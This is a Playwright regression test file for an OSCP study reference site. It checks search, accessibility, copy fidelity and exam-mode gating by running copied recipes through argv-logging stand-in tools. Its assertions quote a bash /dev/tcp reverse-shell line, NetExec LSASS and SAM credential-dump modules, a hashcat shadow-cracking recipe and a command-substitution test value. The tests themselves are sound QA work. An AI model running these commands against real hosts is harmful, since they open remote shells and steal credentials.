// Regression tests run against the actual static app in a Playwright engine.
// Chromium by default; set PW_BROWSER=firefox|webkit for the advisory cross-engine run.
import {chromium, firefox, webkit} from 'playwright';
import fs from 'node:fs/promises';
import http from 'node:http';
import path from 'node:path';
import vm from 'node:vm';
import assert from 'node:assert/strict';
import os from 'node:os';
import {execFileSync} from 'node:child_process';
const root=path.dirname(new URL(import.meta.url).pathname),checks=[],errors=[],failures=[];
const server=http.createServer(async(req,res)=>{
  try{const name=decodeURIComponent(new URL(req.url,'http://localhost').pathname);const f=path.resolve(root,'.'+(name==='/'?'/index.html':name));if(!f.startsWith(root+path.sep))throw Error('path');
    const body=await fs.readFile(f);res.setHeader('Content-Type',({'.html':'text/html','.js':'text/javascript','.css':'text/css','.json':'application/json'})[path.extname(f)]||'application/octet-stream');res.end(body);
  }catch{res.statusCode=404;res.end('Not found')}
});
await new Promise(r=>server.listen(0,'127.0.0.1',r));
const base='http://127.0.0.1:'+server.address().port;
const ENGINES={chromium,firefox,webkit};
const engineName=process.env.PW_BROWSER||'chromium';
const engine=ENGINES[engineName]||chromium;
// CHROME_BIN override and --no-sandbox are Chromium-only; Firefox/WebKit reject them.
const launchOpts=engineName==='chromium'?{...(process.env.CHROME_BIN?{executablePath:process.env.CHROME_BIN}:{}),args:['--no-sandbox']}:{};
console.log('# browser engine:',engineName);
const browser=await engine.launch(launchOpts);
const context=await browser.newContext({viewport:{width:1280,height:900}});
await context.addInitScript(()=>{if(!localStorage.getItem('examMode'))localStorage.setItem('examMode','1');localStorage.setItem('studyModes.v1.preference','pen200')});
const page=await context.newPage();page.on('pageerror',e=>errors.push(e.message));page.on('dialog',d=>d.accept());
page.on('response',r=>{if(r.status()>=400)errors.push('HTTP '+r.status()+' '+new URL(r.url()).pathname)});
// Advisory run: never abort on first failure — record it and keep going so every
// check reports per engine. Cascades (a dirtied page state failing later checks)
// are acceptable noise; the signal is the full per-engine pass/fail list.
const check=async(name,fn)=>{try{await fn();checks.push(name);console.log('PASS '+name)}catch(e){const msg=(e.message||String(e)).split('\n')[0];failures.push(name+' — '+msg);console.log('FAIL '+name+' — '+msg);console.error(e)}};
const goto=async file=>{await page.goto(base+'/'+file);await page.waitForFunction(()=>Boolean(window.__referenceNavigationReady&&window.StudyModes?.ready));};
const board=()=>page.evaluate(()=>JSON.parse(localStorage.getItem('oscp-tracker-v1')));
const fixtureDir=await fs.mkdtemp(path.join(os.tmpdir(),'oscp-recipe-fixture-'));
const fixtureLog=path.join(fixtureDir,'argv.jsonl');
const fixtureEnv={...process.env,PATH:fixtureDir+path.delimiter+process.env.PATH,RECIPE_FIXTURE_LOG:fixtureLog};
// These stand-ins record argv and selected inputs. No real security tool is run.
for(const name of ['nxc','hashcat','autorecon','bash','python3','php','nmap'])await fs.writeFile(path.join(fixtureDir,name),`#!${process.execPath}
const fs=require('node:fs');const args=process.argv.slice(2);const out={tool:${JSON.stringify(name)},args};
if(out.tool==='hashcat')out.hashes=fs.readFileSync(args[2],'utf8');
fs.appendFileSync(process.env.RECIPE_FIXTURE_LOG,JSON.stringify(out)+'\\n');
if(out.tool==='nmap'){
 const index=args.indexOf('-oA');if(index>=0)fs.writeFileSync(args[index+1]+'.nmap',process.env.NMAP_FIXTURE_PORTS||'');
 process.exit(Number(process.env.NMAP_FIXTURE_EXIT||0));
}
`,{mode:0o755});
await fs.writeFile(path.join(fixtureDir,'sudo'),`#!${process.execPath}
const {spawnSync}=require('node:child_process');const args=process.argv.slice(2);
if(args[0]!=='env'||!args[1]?.startsWith('PATH=')||args[2]!=='autorecon')throw Error('Unexpected sudo fixture call');
const result=spawnSync(args[2],args.slice(3),{env:{...process.env,PATH:args[1].slice(5)},stdio:'inherit'});process.exit(result.status??1);
`,{mode:0o755});
async function capturedRun(script){
 await fs.writeFile(fixtureLog,'');
 execFileSync('/bin/bash',['-c',script],{cwd:fixtureDir,env:fixtureEnv});
 return (await fs.readFile(fixtureLog,'utf8')).trim().split('\n').filter(Boolean).map(line=>JSON.parse(line));
}
async function enableRecipeVars(){
 const values={IP:'192.0.2.10',DC:'192.0.2.20',LHOST:'192.0.2.55',LPORT:'4444',U:"lab user'alpha",P:"space ' ; $(printf DO_NOT_RUN) & | end",DOMAIN:'example.test'};
 await page.evaluate(values=>{
  for(const [k,value] of Object.entries(values)){const input=document.querySelector('.fill-in[data-k="'+k+'"]');input.value=value;input.dispatchEvent(new Event('input',{bubbles:true}))}
  const c=document.querySelector('.fill-oncopy input');c.checked=true;c.dispatchEvent(new Event('change',{bubbles:true}));
  window.__testCopies=[];window.__copyText=async v=>window.__testCopies.push(v);
 },values);
 return values;
}
async function recipeCopy(selector){
 return page.locator(selector).evaluate(pre=>{const raw=pre.querySelector('code').textContent;const button=pre.previousElementSibling.querySelector('button.copy')||pre.querySelector('button.copy');button.click();return {raw,copy:window.__testCopies.at(-1)}});
}
async function search(q,extras=false){
 if(!await page.locator('.search-dialog').evaluate(el=>el.open))await page.locator('[data-open-search]').click();
 await page.locator('#search-extras').setChecked(extras);await page.locator('#site-query').fill(q);
 await page.waitForFunction(()=>Array.isArray(window.REFERENCE_SEARCH)&&window.REFERENCE_SEARCH.length>3000);
 return page.locator('.search-result').evaluateAll(els=>els.map(el=>({href:el.getAttribute('href'),text:el.textContent,policy:el.hasAttribute('data-policy-redirect')})));
}
try{
 await goto('index.html');
 await check('full-text search is demand-loaded, not fetched on page navigation',async()=>{
  assert.equal(await page.locator('script[src="search-index.js"]').count(),0,'full index loaded too early');
  assert.equal(await page.evaluate(()=>Boolean(window.REFERENCE_SEARCH)),false,'full index materialized before search');
  assert.ok(await page.locator('.display-controls').count(),'display preferences available across pages');
 });
 await check('failed full-text loading exposes a working explicit retry',async()=>{
  const c=await browser.newContext();
  let unavailable=true;
  await c.route('**/search-index.js', route=>unavailable?route.abort():route.continue());
  const p=await c.newPage();
  try{
    await p.goto(base+'/index.html');
    await p.waitForFunction(()=>window.__referenceNavigationReady);
    await p.locator('[data-open-search]').click();
    await p.locator('#site-query').fill('credentials');
    await p.locator('[data-search-retry]').waitFor({state:'visible'});
    assert.match(await p.locator('#search-count').textContent(),/unavailable/i);
    unavailable=false;
    await p.locator('[data-search-retry]').click();
    await p.waitForFunction(()=>Array.isArray(window.REFERENCE_SEARCH)&&window.REFERENCE_SEARCH.length>3000);
    assert.equal(await p.locator('[data-search-retry]').isVisible(),false);
    assert.equal(await p.locator('script[src="search-index.js"]').count(),1,'one successful full-text script remains');
  }finally{await c.close()}
 });
 await check('long code examples allow keyboard horizontal scrolling without extra short-code tab stops',async()=>{
  await page.setViewportSize({width:320,height:760});
  await goto('enumeration.html');
  // Reveal collapsed in-scope sections (collapse.js hides them with .sec-hidden)
  // and wait for the code font so a wide block is deterministically detectable.
  await page.evaluate(()=>document.fonts?.ready);
  await page.evaluate(()=>document.querySelectorAll('main .sec-hidden').forEach(el=>el.classList.remove('sec-hidden')));
  await page.waitForFunction(()=>!!document.querySelector('pre.scrollable-code'));
  const pre=page.locator('pre.scrollable-code').first();
  assert.equal(await pre.getAttribute('tabindex'),'0');
  assert.match(await pre.getAttribute('aria-label'),/scrollable code/i);
  await pre.focus();
  const before=await pre.evaluate(el=>el.scrollLeft);
  await page.keyboard.press('ArrowRight');
  await page.keyboard.press('ArrowRight');
  await page.waitForTimeout(80);
  assert.ok(await pre.evaluate(el=>el.scrollLeft)>before,'arrow-key scrolling did not move wide code');
  const focusPollution=await page.locator('pre:not(.scrollable-code)').evaluateAll(blocks =>
    blocks.filter(pre=>pre.hasAttribute('tabindex')).length);
  assert.equal(focusPollution,0,'short code blocks must not create extra Tab stops');
  await page.setViewportSize({width:1280,height:900});
 });
 await check('search results have a named region and descriptions',async()=>{
  await goto('index.html');
  await page.locator('[data-open-search]').click();
  await page.locator('#site-query').fill('credential');
  await page.waitForFunction(()=>window.REFERENCE_SEARCH?.length>3000);
  assert.equal(await page.locator('#search-results').getAttribute('role'),'region');
  assert.equal(await page.locator('#site-query').getAttribute('aria-controls'),'search-results');
  assert.equal(await page.locator('#site-query').getAttribute('aria-describedby'),'search-count');
  await page.locator('#site-query').fill('credential');
  assert.ok(await page.locator('.search-result').count()>0);
  await page.locator('[data-search-close]').click();
 });
 await check('reading preferences are accessible and persist on navigation',async()=>{
  await page.locator('.display-controls>summary').click();
  await page.locator('button[data-read-width="focus"]').click();
  await page.locator('button[data-read-text="large"]').click();
  assert.equal(await page.locator('button[data-read-width="focus"]').getAttribute('aria-pressed'),'true');
  assert.equal(await page.locator('button[data-read-text="large"]').getAttribute('aria-pressed'),'true');
  await goto('services.html');
  assert.equal(await page.locator('body').getAttribute('data-read-width'),'focus');
  assert.equal(await page.locator('body').getAttribute('data-read-text'),'large');
  await page.locator('.site-directory>summary').click();
  assert.ok(await page.locator('.directory-recent a[href*="index.html"]').count(),'recent pages not rendered');
  await page.locator('.site-directory>summary').click();
  await page.locator('.display-controls>summary').click();
  await page.locator('button[data-read-width="standard"]').click();
  await page.locator('button[data-read-text="normal"]').click();
  await goto('index.html');
 });
 await check('ident and port 113 rank the protocol card in the first three',async()=>{for(const q of ['ident','113'])assert.ok((await search(q)).slice(0,3).some(r=>r.href==='services.html#nav-113-ident'),q)});
 await check('keyboard search selects results and Escape restores focus',async()=>{
  await search('ident');await page.locator('#site-query').focus();await page.keyboard.press('ArrowDown');assert.equal(await page.evaluate(()=>document.activeElement.classList.contains('search-result')),true);
  await page.keyboard.press('Escape');assert.equal(await page.locator('.search-dialog').evaluate(el=>el.open),false);assert.equal(await page.locator('[data-open-search]').evaluate(el=>el===document.activeElement),true);
 });
 await check('OSCP searches reach visible policy for relay and client-side coercion',async()=>{
  for(const q of ['ntlmrelayx','.lnk','library-ms']){const rows=await search(q);assert.ok(rows.some(r=>r.href==='oscp-tool-safety.html#matrix'),q+JSON.stringify(rows.slice(0,4)));assert.ok(rows.every(r=>!r.text.includes('capturing a challenge-response is fine')))}
 });
 await check('restricted search extras redirect to policy rather than a hidden anchor',async()=>{const rows=await search('ntlmrelayx',true);assert.ok(rows.some(r=>r.policy));assert.ok(rows.filter(r=>r.policy).every(r=>r.href==='oscp-tool-safety.html#matrix'))});
 await check('adPEAS, gcore, unknown SUID, runtime library and Openfire are retrievable',async()=>{
  for(const [q,href] of [['adpeas','ad.html#adpeas-run'],['gcore','privesc.html#gcore-credential-workflow'],['start-stop-daemon','privesc.html#unknown-suid-workflow'],['runtime shared','privesc.html#runtime-library-workflow'],['openfire','web.html#openfire-console-workflow']])assert.ok((await search(q)).some(r=>r.href===href),q);
 });
 await check('direct restricted hashes offer visible policy and deliberate lab preview',async()=>{
  await goto('tools.html#shells-and-transfer-client-side-lnk-library-ms');await page.locator('#restricted-topic-notice').waitFor({state:'visible'});assert.equal(await page.locator('#shells-and-transfer-client-side-lnk-library-ms').isVisible(),false);
  await page.getByRole('button',{name:'Preview this lab topic'}).click();assert.equal(await page.locator('#shells-and-transfer-client-side-lnk-library-ms').isVisible(),true);assert.equal(await page.evaluate(()=>localStorage.getItem('examMode')),'1');
 });
 await goto('pivot-card.html#ligolo');
 await check('PowerShell, Ligolo console and configuration sketches copy exact bytes',async()=>{
  await page.evaluate(()=>{const c=document.querySelector('.fill-oncopy input');c.checked=true;c.dispatchEvent(new Event('change',{bubbles:true}));const ip=document.querySelector('.fill-in[data-k="IP"]');ip.value='192.0.2.10';ip.dispatchEvent(new Event('input',{bubbles:true}));window.__testCopies=[];window.__copyText=async v=>window.__testCopies.push(v)});
  for(const selector of ['pre[data-copy-shell="powershell"]','pre[data-copy-shell="console"]','pre[data-copy-kind="sketch"]']){
   const result=await page.locator(selector).first().evaluate(pre=>{const raw=pre.querySelector('code').textContent;pre.previousElementSibling.querySelector('button.copy').click();return {raw,copy:window.__testCopies.at(-1)}});assert.equal(result.copy,result.raw);
  }
  const pairs=await page.evaluate(()=>{const raw='echo "$IP"';return [window.__fillApply(raw,{shell:'bash',mixed:true}),window.__fillApply(raw,{shell:'bash',sketch:true}),window.__fillApply(raw,{shell:'bash'})]});assert.equal(pairs[0],'echo "$IP"');assert.equal(pairs[1],pairs[0]);assert.match(pairs[2],/export IP='192\.0\.2\.10'/);
 });
 await page.reload();
 await check('clipboard failure preserves the exact PowerShell template',async()=>{
  await page.locator('#pivot-agent-os > summary').click();
  await page.evaluate(()=>Object.defineProperty(navigator,'clipboard',{value:{writeText:async()=>{throw Error('fixture denied')}}}));
  const raw=await page.locator('pre[data-copy-shell="powershell"]').first().evaluate(pre=>{pre.previousElementSibling.querySelector('button.copy').click();return pre.querySelector('code').textContent});
  await page.locator('pre[data-copy-shell="powershell"] .copy-fallback').first().waitFor({state:'visible'});assert.equal(await page.locator('pre[data-copy-shell="powershell"] .copy-fallback').first().inputValue(),raw);
 });
 await check('copy-script failure fallback preserves configuration-sketch bytes',async()=>{
  await page.route('**/copy.js',route=>route.abort());await page.reload();await page.waitForFunction(()=>window.__referenceNavigationReady);
  await page.locator('#section-jump').selectOption('chisel');
  await page.evaluate(()=>{const input=document.querySelector('.fill-in[data-k="LHOST"]');input.value='192.0.2.55';input.dispatchEvent(new Event('input',{bubbles:true}));const c=document.querySelector('.fill-oncopy input');c.checked=true;c.dispatchEvent(new Event('change',{bubbles:true}))});
  const pre=page.locator('pre[data-copy-kind="sketch"]').first(),raw=await pre.locator('code').textContent();await pre.locator('button.copy').click();assert.equal(await pre.locator('.copy-fallback').inputValue(),raw);
  await page.unroute('**/copy.js');
 });
 await goto('creds-card.html');
 const recipeValues=await enableRecipeVars();
 await check('credential Windows and Kali recipes keep their own copy context',async()=>{
  for(const id of ['cc-lsass-native','cc-sam-native','cc-apps-native','cc-ntds-vss','cc-gpp-native']){
   const copied=await recipeCopy('#'+id);assert.equal(copied.copy,copied.raw,id);assert.doesNotMatch(copied.copy,/^export /m);
   assert.equal(await page.locator('#'+id).getAttribute('data-copy-shell'),'cmd');
  }
  for(const id of ['cc-lsass-parse','cc-sam-parse','cc-ntds-parse']){
   const copied=await recipeCopy('#'+id);assert.equal(copied.copy,copied.raw,id);assert.doesNotMatch(copied.copy,/^(?:reg save|rundll32|diskshadow|findstr)\b/m);
  }
 });
 await check('each copied LSASS choice invokes one module and preserves literal credential arguments',async()=>{
  for(const method of ['lsassy','nanodump','procdump']){
   const copied=await recipeCopy('#cc-lsass-'+method);const calls=await capturedRun(copied.copy);
   assert.deepEqual(calls,[{tool:'nxc',args:['smb',recipeValues.IP,'-u',recipeValues.U,'-p',recipeValues.P,'-M',method]}]);
  }
 });
 await check('copied autologon checks select the DC SYSVOL and host registry separately',async()=>{
  for(const [id,target,module] of [['cc-autologon-gpp',recipeValues.DC,'gpp_autologin'],['cc-autologon-host',recipeValues.IP,'reg-winlogon']]){
   const copied=await recipeCopy('#'+id);assert.deepEqual(await capturedRun(copied.copy),[{tool:'nxc',args:['smb',target,'-u',recipeValues.U,'-p',recipeValues.P,'-M',module]}]);
  }
 });
 await check('copied shadow recipe passes only SHA-512-crypt hashes and rejects other or empty inputs',async()=>{
  const hash='$6$fixture$'+'A'.repeat(86),rounds='$6$rounds=7000$fixture$'+'B'.repeat(86);
  await fs.writeFile(path.join(fixtureDir,'shadow'),`alice:${hash}:20000:0:99999:7:::\nbob:${rounds}:20000:0:99999:7:::\nyescrypt:$y$j9T$fixture$digest:20000:0:99999:7:::\nsha256:$5$fixture$digest:20000:0:99999:7:::\nlocked:!${hash}:20000:0:99999:7:::\nempty::20000:0:99999:7:::\n`);
  const copied=await recipeCopy('#cc-shadow-hashcat'),calls=await capturedRun(copied.copy);
  assert.equal(calls.length,2);assert.ok(calls.every(c=>c.tool==='hashcat'&&c.args[0]==='-m'&&c.args[1]==='1800'&&c.hashes===hash+'\n'+rounds+'\n'));
  assert.equal(calls[0].args[3],'/usr/share/wordlists/rockyou.txt');assert.equal(calls[1].args[3],'--show');
  await fs.writeFile(path.join(fixtureDir,'shadow'),'empty::20000:0:99999:7:::\nyescrypt:$y$j9T$fixture$digest:20000:0:99999:7:::\n');
  assert.deepEqual(await capturedRun(copied.copy),[]);
  const john=await recipeCopy('#cc-shadow-john');assert.match(john.copy,/unshadow passwd shadow/);assert.doesNotMatch(john.copy,/\bhashcat\b/);
 });
 await goto('ad.html#active-directory-scoped-share-triage');
 await enableRecipeVars();
 await check('Snaffler Windows copy remains exact with Bash variable filling enabled',async()=>{
  const copied=await recipeCopy('#snaffler-windows');assert.equal(copied.copy,copied.raw);assert.doesNotMatch(copied.copy,/^export |^nxc /m);assert.match(copied.copy,/\$UNC_PATH = '\\\\SERVER\\SHARE'/);
  const survey=await recipeCopy('#snaffler-share-survey');assert.match(survey.copy,/^export /);assert.doesNotMatch(survey.copy,/Snaffler\.exe/);
 });
 await check('Snaffler clipboard failure preserves PowerShell text without Bash setup',async()=>{
  await page.reload();await page.waitForFunction(()=>window.__fillApply&&window.__referenceNavigationReady);
  await page.evaluate(()=>Object.defineProperty(navigator,'clipboard',{value:{writeText:async()=>{throw Error('fixture denied')}}}));
  const raw=await page.locator('#snaffler-windows code').textContent();await page.locator('#snaffler-windows').evaluate(pre=>pre.previousElementSibling.querySelector('button.copy').click());
  await page.locator('#snaffler-windows .copy-fallback').waitFor({state:'visible'});assert.equal(await page.locator('#snaffler-windows .copy-fallback').inputValue(),raw);
 });
 await check('Snaffler copy-script failure fallback preserves PowerShell text',async()=>{
  await page.route('**/copy.js',route=>route.abort());await page.reload();await page.waitForFunction(()=>window.__referenceNavigationReady);
  const raw=await page.locator('#snaffler-windows code').textContent();await page.locator('#snaffler-windows button.copy').click();
  assert.equal(await page.locator('#snaffler-windows .copy-fallback').inputValue(),raw);await page.unroute('**/copy.js');
 });
 await check('both AutoRecon recipes preserve the operator PATH and target through the root invocation',async()=>{
  for(const file of ['tools.html','enumeration.html']){
   await goto(file);const raw=await page.locator('main pre code').evaluateAll(nodes=>nodes.map(n=>n.textContent).find(c=>c.includes('sudo env "PATH=$PATH" autorecon')));
   const invocation=raw.split('\n').find(line=>/^sudo env .* autorecon /.test(line));
   assert.deepEqual(await capturedRun('export IP=192.0.2.10\n'+invocation),[{tool:'autorecon',args:['192.0.2.10']}]);
  }
 });
 await check('CE acquisition and labelled legacy report alternatives expose the correct entry points',async()=>{
  for(const file of ['tool-sources.html','pivoting.html','report-corp-adset.html']){
   await goto(file);const code=await page.locator('main code').allTextContents();assert.ok(code.some(c=>c.includes('bloodhound-ce-python')),file);
   if(file.startsWith('report-'))assert.ok(await page.locator('[data-collector-flavour="legacy"]').isVisible());
  }
 });
 await check('backup_operator hides the full chain in OSCP mode while preserving options and manual guidance',async()=>{
  await goto('nxc-modules.html#nav-backup-operator');assert.equal(await page.locator('#backup-operator-chain-review').isVisible(),false);assert.equal(await page.locator('#backup-operator-options').isVisible(),true);
  assert.match(await page.locator('#nav-backup-operator').locator('..').textContent(),/first parsed SAM account/);
  assert.ok((await search('backup_operator')).some(r=>r.href==='nxc-modules.html#nav-backup-operator'));
  assert.ok((await search('backup_operator',true)).some(r=>r.policy));await page.locator('[data-search-close]').click();
  await goto('nxc-modules.html#backup-operator-chain-review');await page.locator('#restricted-topic-notice').waitFor({state:'visible'});assert.equal(await page.locator('#backup-operator-chain-review').isVisible(),false);
  await page.getByRole('button',{name:'Preview this lab topic'}).click();assert.equal(await page.locator('#backup-operator-chain-review').isVisible(),true);assert.equal(await page.evaluate(()=>localStorage.getItem('examMode')),'1');
 });
 await check('copied shell alternatives pass callback values as literal arguments without opening a connection',async()=>{
  await goto('shell-card.html');const values=await enableRecipeVars();
  const bash=await recipeCopy('#shell-reverse-bash');assert.deepEqual(await capturedRun(bash.copy),[{tool:'bash',args:['-c',`bash -i >& /dev/tcp/${values.LHOST}/${values.LPORT} 0>&1`]}]);
  for(const [id,tool,flag] of [['shell-reverse-python','python3','-c'],['shell-reverse-php','php','-r']]){
   const copied=await recipeCopy('#'+id),calls=await capturedRun(copied.copy);assert.equal(calls.length,1);assert.equal(calls[0].tool,tool);assert.equal(calls[0].args[0],flag);assert.deepEqual(calls[0].args.slice(-2),[values.LHOST,values.LPORT]);assert.doesNotMatch(calls[0].args[1],/\$\{LHOST\}/);
  }
 });
 await check('first-pass scan fixtures probe only sorted open TCP ports and stop on empty or failed coverage',async()=>{
  await goto('enumeration.html#external');await enableRecipeVars();
  const setup=await recipeCopy('#first-pass-priority'),full=await recipeCopy('#first-pass-full-tcp'),services=await recipeCopy('#first-pass-services');
  const script=[setup.copy,full.copy,services.copy].join('\n');
  fixtureEnv.NMAP_FIXTURE_PORTS='65535/tcp open unknown\n80/tcp open http\n22/tcp open ssh\n443/tcp open|filtered https\n161/udp open snmp\n5/tcp closed rje\n80/tcp open http\n';
  let calls=await capturedRun(script);assert.equal(calls.length,3);assert.equal(calls[2].args[calls[2].args.indexOf('-p')+1],'22,80,65535');
  fixtureEnv.NMAP_FIXTURE_PORTS='22/tcp filtered ssh\n161/udp open snmp\n';calls=await capturedRun(script);assert.equal(calls.length,2);
  fixtureEnv.NMAP_FIXTURE_PORTS='80/tcp open http\n';fixtureEnv.NMAP_FIXTURE_EXIT='1';calls=await capturedRun(script);assert.equal(calls.length,2);delete fixtureEnv.NMAP_FIXTURE_EXIT;delete fixtureEnv.NMAP_FIXTURE_PORTS;
 });
 await check('general first-pass branches and completion criteria are reachable in OSCP search',async()=>{
  await goto('enumeration.html#first-pass');assert.ok(await page.locator('#first-pass').isVisible());
  for(const anchor of ['first-pass','first-pass-standalone','first-pass-ad','first-pass-ledger'])assert.equal(await page.locator('.topic-list a[href="#'+anchor+'"]').count(),1);
  for(const [q,anchor] of [['standalone branch','first-pass-standalone'],['AD branch','first-pass-ad'],['evidence ledger','first-pass-ledger']])assert.ok((await search(q)).some(r=>r.href==='enumeration.html#'+anchor),q);
  await page.locator('[data-search-close]').click();await goto('ad.html#ad-assumed-breach');assert.match(await page.locator('#ad-first-graph code').textContent(),/--collection DCOnly/);
 });
 await check('live and static checklist text agree and preserve the complete checklist item set',async()=>{
  await goto('cheatsheet.html');const live=await page.locator('[id^="checklist-"]').evaluateAll(nodes=>nodes.filter(n=>!n.id.startsWith('checklist-phase-')).map(n=>({id:n.id,text:n.textContent.replace(/\s+/g,' ').trim()})));
  await page.goto(base+'/checklist-static.html');await page.waitForSelector('.static-check');const staticRows=await page.locator('.static-check').evaluateAll(nodes=>nodes.map(n=>({id:n.id,text:n.textContent.replace(/\s+/g,' ').trim()})));
  assert.equal(live.length,staticRows.length);assert.equal(new Set(live.map(n=>n.id)).size,live.length);
  const contents=new Map(staticRows.map(n=>[n.id,n.text]));for(const row of live)assert.ok(contents.get(row.id)?.includes(row.text.replace(/^(?:CORE|CHECK|BANNED|OFFSEC-NAMED)\s*/,''))||row.text.includes(contents.get(row.id)),row.id);
 });
 await check('correcting the secret-collection rights label preserves its saved checklist state',async()=>{
  let hash=2166136261;for(const ch of 'AD\u241fDump secrets with NetExec only where you are admin'){hash^=ch.charCodeAt(0);hash=Math.imul(hash,16777619)}
  const id='ad-'+(hash>>>0).toString(36);await page.evaluate(id=>localStorage.setItem('oscp-checklist-v4',JSON.stringify({[id]:true})),id);
  await goto('cheatsheet.html');assert.match(await page.locator('#checklist-'+id+' label').textContent(),/required rights/);assert.equal(await page.locator('#checklist-'+id+' input').isChecked(),true);
 });
 const legacy={version:2,mode:'exam',rows:[1,2,3].map(n=>({id:'standalone-'+n,slot:'standalone-'+n,type:'Standalone',name:'target'+n,ip:'192.0.2.'+n,local:true,proof:true,localShot:true,proofShot:true,localSubmit:true,proofSubmit:true,notes:'retained'})),trainingRows:[],adpts:40,adVerified:true};
 await page.evaluate(value=>localStorage.setItem('oscp-tracker-v1',JSON.stringify(value)),legacy);await goto('tracker.html');
 await check('unknown date is neutral; selected dates use the current published planning model',async()=>{
  assert.equal(await page.locator('#pts').textContent(),'100');assert.equal(await page.locator('#bar').evaluate(el=>el.classList.contains('passed')),false);
  await page.locator('#examDate').fill('2026-11-30');await page.locator('#examDate').dispatchEvent('change');assert.equal(await page.locator('#bar').evaluate(el=>el.classList.contains('passed')),true);
  await page.locator('#examDate').fill('2026-12-01');await page.locator('#examDate').dispatchEvent('change');assert.equal(await page.locator('#bar').evaluate(el=>el.classList.contains('passed')),false);assert.match(await page.locator('#passmsg').textContent(),/equated scaled scoring/);assert.equal((await board()).version,3);assert.equal((await board()).rows[0].notes,'retained');
 });
 await check('date and new measurements export, import and preserve old board data',async()=>{
  const downloadEvent=page.waitForEvent('download');await page.locator('#export').click();const download=await downloadEvent;const exported=JSON.parse(await fs.readFile(await download.path(),'utf8'));assert.equal(exported.examDate,'2026-12-01');assert.equal(exported.policyReviewed,'2026-10-27');assert.equal(exported.version,3);
  await page.locator('#examDate').fill('2026-11-30');await page.locator('#examDate').dispatchEvent('change');
  await page.locator('#importFile').setInputFiles({name:'restore.json',mimeType:'application/json',buffer:Buffer.from(JSON.stringify(exported))});await page.waitForFunction(()=>JSON.parse(localStorage.getItem('oscp-tracker-v1')).examDate==='2026-12-01');
  const before=await board();await page.locator('#importFile').setInputFiles({name:'bad.json',mimeType:'application/json',buffer:Buffer.from(JSON.stringify({...before,examDate:'2026-02-30'}))});await page.waitForTimeout(30);assert.deepEqual(await board(),before);
 });
 await page.locator('#trainMode').click();await page.locator('#loadRoadmap').click();
 await check('representative pages render without JavaScript errors or missing assets',async()=>{
  for(const name of ['services.html','enumeration.html','ad.html#adpeas-run','oscp-tool-safety.html#matrix','privesc.html#gcore-credential-workflow','web.html#openfire-console-workflow','transfers.html#scp-transport-fallback'])await goto(name);
  assert.deepEqual(errors,[]);
 });
 await check('search and training controls remain usable on narrow mobile viewport',async()=>{
  await page.setViewportSize({width:375,height:812});await goto('index.html');await search('ident');assert.ok(await page.locator('.search-result').first().isVisible());await page.locator('[data-search-close]').click();
  await goto('tracker.html');assert.ok(await page.locator('#loadRoadmap').isVisible());assert.ok(await page.locator('#trainingSummary').isVisible());
  assert.ok(await page.evaluate(()=>document.documentElement.scrollWidth<=innerWidth+1));
  if(process.env.QA_SCREENSHOT){await page.locator('#trainingSummary').scrollIntoViewIfNeeded();await page.screenshot({path:process.env.QA_SCREENSHOT});}
 });
 await check('quick cards and task guides fit a narrow mobile viewport without errors',async()=>{
  for(const [file,anchor] of [['shell-card.html','rev-linux'],['web-card.html','first'],['lpe-card.html','win-enum'],['pivot-card.html','chisel'],['creds-card.html','cc-lsass'],['enumeration.html','first-pass'],
    ['ad-creds-card.html','start'],['host-creds-card.html','context'],['access-card.html','material'],['scripts-card.html','prepare'],['transfer-card.html','verify'],['database-card.html','context'],
    ['credential-workflows.html','access-matrix'],['script-workflows.html','run-enumerator'],['quick-cards.html','first-pass']]){
   await goto(file+'#'+anchor);assert.ok(await page.locator('#'+anchor).isVisible());assert.ok(await page.evaluate(()=>document.documentElement.scrollWidth<=innerWidth+1),file);
   if(process.env.QA_DIR){await fs.mkdir(process.env.QA_DIR,{recursive:true});await page.screenshot({path:path.join(process.env.QA_DIR,file.replace('.html','-mobile.png'))});}
  }
  assert.deepEqual(errors,[]);
 });
 await check('quick card picker replaces the long card tab strip',async()=>{
  await goto('quick-cards.html');
  const choices=await page.locator('.task-route-grid a').evaluateAll(nodes=>nodes.map(node=>node.getAttribute('href')));
  assert.ok(choices.includes('transfer-card.html')&&choices.includes('database-card.html')&&choices.includes('scripts-card.html'));
  await goto('database-card.html#context');
  assert.equal(await page.locator('.page-tabs a').count(),2);
  assert.equal(await page.locator('.page-tabs a').first().evaluate(a=>new URL(a.href).pathname.split('/').pop()),'quick-cards.html');
  await page.locator('#db-mssql-choice > summary').click();
  assert.ok(await page.locator('#db-mssql-context').isVisible());
  assert.equal(await page.locator('#db-mysql-choice').evaluate(node=>node.open),false);
 });
 await check('home branches go directly to tasks and preserved home sections reveal by hash',async()=>{
  await goto('index.html');
  assert.ok(await page.locator('.decision-routes a').count()>=6);
  for(const href of ['enumeration.html#first-pass-standalone','web-card.html#first','host-creds-card.html#context','lpe-card.html#linux-enum','lpe-card.html#win-enum','ad-creds-card.html#start'])
   assert.equal(await page.locator('.decision-routes a[href="'+href+'"]').count(),1);
  await goto('index.html#nav-destinations');assert.ok(await page.locator('#nav-destinations').isVisible());
  await goto('index.html#nav-do-not-skip-this-loop');assert.ok(await page.locator('#nav-do-not-skip-this-loop').isVisible());
  await goto('quick-cards.html');
  assert.equal(await page.locator('nav[aria-label="Starting branch quick cards"] a').count(),5);
  assert.ok(await page.locator('nav[aria-label="Supporting task quick cards"] a').count()>=6);
 });
 await check('task menus retain the current page, full directory and full-reference tabs',async()=>{
  await goto('script-workflows.html');assert.equal(await page.locator('.page-tabs a').count(),4);
  assert.equal(await page.locator('.page-tabs a[aria-current="page"]').evaluate(a=>new URL(a.href).pathname.split('/').pop()),'script-workflows.html');
  await page.locator('.site-directory > summary').click();
  {const dirFiles=new Set(await page.locator('.directory-grid a').evaluateAll(as=>as.map(a=>new URL(a.href).pathname.split('/').pop())));for(const file of ['penelope.html','evil-winrm.html','tools.html','pivoting.html','credentials.html'])assert.ok(dirFiles.has(file),file);}
  await page.locator('.site-directory > summary').click();
  const fullCount=await page.evaluate(()=>window.REFERENCE_SITE.groups.find(group=>group.pages.some(item=>item.file==='script-workflows.html')).pages.length);
  try{
   await page.locator('[data-global-exam]').click();
   assert.equal(await page.locator('.page-tabs a').count(),fullCount);
  }finally{
   // A failed assertion must not leave later OSCP search tests in full-reference mode.
   if(await page.evaluate(()=>localStorage.getItem('examMode'))!=='1')await page.locator('[data-global-exam]').click();
  }
  assert.equal(await page.locator('.page-tabs a').count(),4);
 });
 await check('priority topics keep uncommon topics searchable and fully expandable',async()=>{
  await goto('web.html');await page.locator('.topics-toggle').click();
  assert.equal(await page.locator('.topic-list .topic-priority:visible').count(),8);
